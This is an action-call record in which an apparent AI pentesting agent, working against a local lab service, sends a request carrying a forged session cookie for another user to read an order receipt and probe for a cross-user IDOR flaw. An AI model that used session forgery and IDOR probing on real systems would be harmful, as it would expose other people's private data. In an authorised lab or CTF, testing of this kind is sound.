# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 构造带有效签名的user_id=10031 session并访问已知订单receipt

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回200且内容非755字节则可能命中跨用户IDOR","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxMDAzMX0.ahvz9g.7koaa3fSuSJvEt6CHOrqIGnAoto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32844/order/300123/receipt"},"human_readable_thought":"构造带有效签名的user_id=10031 session并访问已知订单receipt","identifier":"forge_valid_session_user_10031","next_movements":[{"id":"jwt_forge_cross_user","op":"done"},{"id":"idor_conclusion","op":"done"},{"id":"idor_batch_fuzz","op":"done"}]}
```

